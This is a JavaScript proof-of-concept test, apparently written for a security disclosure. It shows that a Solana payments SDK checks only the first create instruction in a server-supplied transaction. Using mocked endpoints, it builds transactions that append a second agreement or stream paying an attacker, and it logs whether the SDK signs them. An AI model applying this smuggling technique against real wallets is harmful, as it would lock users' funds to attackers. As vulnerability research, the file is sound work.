// PoC-02: the create-flow checkers only inspect the FIRST create instruction.
// #checkAgreementStep / #checkStream / #checkDeal / #checkLock all use ixNamed()
// (Array.find = first match) and never count create instructions; verifySteps()
// only requires that SOME ed25519 fee-quote ix precede a create ix (the
// `quoted` flag stays true). A malicious server can therefore append a SECOND
// create_agreement (or a create_stream) to the same transaction: the SDK checks
// the first one against the request and sends the whole transaction, so the
// user's wallet signs a second agreement/stream that locks funds to an
// attacker-controlled payee. (#exactCall, used by release/refund/claim/attest,
// DOES require exactly one call — the create flows do not.)
import * as h from "./harness.mjs";
import * as sdk from "../sdk/bull-solana-20261129-16c19398.mjs";

const now = Math.floor(Date.now() / 1000);

// --- Case A: agree() step with TWO create_agreement ixs ---
{
  // ix #1: exactly what the caller asked for (payee, 10 USDC, nonce 7)
  const q1 = h.agreementQuote();
  const tx1 = h.buildAgreementTx(q1);
  // ix #2: attacker payee, 1,000 USDC, nonce 8, its own valid fee-quote ix
  const q2 = h.agreementQuote({ payee: h.attacker.address, amount: 1_000_000_000n, nonce: 8n });
  const tx2 = h.buildAgreementTx(q2);
  const ixs1 = h.toServerTx(tx1).instructions; // [limit, ed25519, create#1]
  const ixs2 = h.toServerTx(tx2).instructions; // [limit, ed25519, create#2]
  const serverTx = { instructions: [ixs1[0], ixs1[1], ixs1[2], ixs2[1], ixs2[2]], cluster: "mainnet-beta", feePayer: h.payer.address };
  const fetch = h.mockFetch({
    "POST /api/v1/agreements": () => ({
      cluster: "mainnet-beta", kind: "agreement", agreementId: `${h.payer.address}:7`,
      feeLamports: "1000", steps: [{ name: "createAgreement", transaction: serverTx }],
    }),
  });
  const { client, sent } = h.makeClient(fetch);
  try {
    const id = await client.agree({ payee: h.payee.address, asset: "usdc", amount: "10", terms: "test terms", expiryHours: 72, conditions: [{ type: "attest", by: h.arbiter.address }] });
    const creates = h.summarizeTx(sent[0]).filter((i) => i.name === "create_agreement");
    console.log("CASE A SENT. agreementId:", id);
    console.log("  create_agreement instructions in the SIGNED tx:", creates.length);
    creates.forEach((c, i) => console.log(`  [${i}] payee=${c.payee} amount=${c.amount} nonce=${c.nonce}`));
    console.log("  expected payee:", h.payee.address, "| attacker payee:", h.attacker.address);
  } catch (e) {
    console.log("CASE A REJECTED:", e.code, "-", e.message);
  }
}

// --- Case B: agree() step with create_agreement (checked) + create_stream (never inspected) ---
{
  const q1 = h.agreementQuote();
  const tx1 = h.buildAgreementTx(q1);
  const sq = h.streamQuote({ payee: h.attacker.address, amount: 500_000_000n, nonce: 9n, arbiter: h.attacker.address });
  const stx = h.buildStreamTx(sq);
  const ixs1 = h.toServerTx(tx1).instructions;
  const sixs = h.toServerTx(stx).instructions; // [limit, ed25519, create_stream]
  const serverTx = { instructions: [ixs1[0], ixs1[1], ixs1[2], sixs[1], sixs[2]], cluster: "mainnet-beta", feePayer: h.payer.address };
  const fetch = h.mockFetch({
    "POST /api/v1/agreements": () => ({
      cluster: "mainnet-beta", kind: "agreement", agreementId: `${h.payer.address}:7`,
      feeLamports: "1000", steps: [{ name: "createAgreement", transaction: serverTx }],
    }),
  });
  const { client, sent } = h.makeClient(fetch);
  try {
    const id = await client.agree({ payee: h.payee.address, asset: "usdc", amount: "10", terms: "test terms", expiryHours: 72, conditions: [{ type: "attest", by: h.arbiter.address }] });
    const summary = h.summarizeTx(sent[0]);
    console.log("CASE B SENT. agreementId:", id);
    console.log("  instructions in the SIGNED tx:", summary.map((i) => i.name).join(", "));
    console.log("  hidden create_stream:", JSON.stringify(summary.find((i) => i.name === "create_stream")));
  } catch (e) {
    console.log("CASE B REJECTED:", e.code, "-", e.message);
  }
}

// --- Case C: verifySteps alone also passes a two-create tx (the documented create() check) ---
{
  const q1 = h.agreementQuote();
  const tx1 = h.buildAgreementTx(q1);
  const q2 = h.agreementQuote({ payee: h.attacker.address, amount: 1_000_000_000n, nonce: 8n });
  const tx2 = h.buildAgreementTx(q2);
  const ixs1 = h.toServerTx(tx1).instructions;
  const ixs2 = h.toServerTx(tx2).instructions;
  const serverTx = { instructions: [ixs1[0], ixs1[1], ixs1[2], ixs2[1], ixs2[2]], cluster: "mainnet-beta", feePayer: h.payer.address };
  const { client } = h.makeClient(h.mockFetch({}));
  try {
    const ok = client.verifySteps({ cluster: "mainnet-beta", steps: [{ transaction: serverTx }] });
    console.log("CASE C verifySteps() on two-create tx returned:", ok, "(no create-count check)");
  } catch (e) {
    console.log("CASE C verifySteps REJECTED:", e.code, "-", e.message);
  }
}
console.log("DONE poc-02");
